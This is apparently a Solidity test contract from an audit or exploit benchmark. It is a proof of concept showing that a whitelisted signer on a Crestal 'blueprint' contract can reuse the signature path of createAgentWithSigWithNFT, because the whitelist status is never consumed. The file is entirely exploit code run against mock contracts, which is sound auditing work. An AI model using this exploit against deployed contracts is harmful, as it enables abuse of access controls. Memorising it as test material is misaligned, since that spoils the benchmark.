// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L02_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);

        address signer = vm.addr(PK);
        _attacker(signer);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(signer);
        nft.mint(signer, 1);
        nft.mint(signer, 2);

        string memory prop = "proposal";
        string memory url = "app.crestal.network";

        bool ok1 = _submitSigPath(bytes32(uint256(1)), prop, url, 1, "whitelistedSignerSigPath1");
        assertTrue(ok1, "first sig path call failed");
        assertEq(uint8(blueprint.whitelistUsers(signer)), 1, "whitelist status changed after sig path");

        bool ok2 = _submitSigPath(bytes32(uint256(2)), prop, url, 2, "whitelistedSignerSigPath2");
        assertTrue(ok2, "second sig path call failed");
        assertEq(uint8(blueprint.nftTokenIdMap(1)), 2, "token 1 not pickup");
        assertEq(uint8(blueprint.nftTokenIdMap(2)), 2, "token 2 not pickup");
    }

    function _submitSigPath(
        bytes32 projectId,
        string memory prop,
        string memory url,
        uint256 tokenId,
        string memory label
    ) private returns (bool) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)")),
            projectId,
            prop,
            address(0),
            url,
            sig,
            tokenId
        );

        return _bypass(label, address(blueprint), data);
    }
}
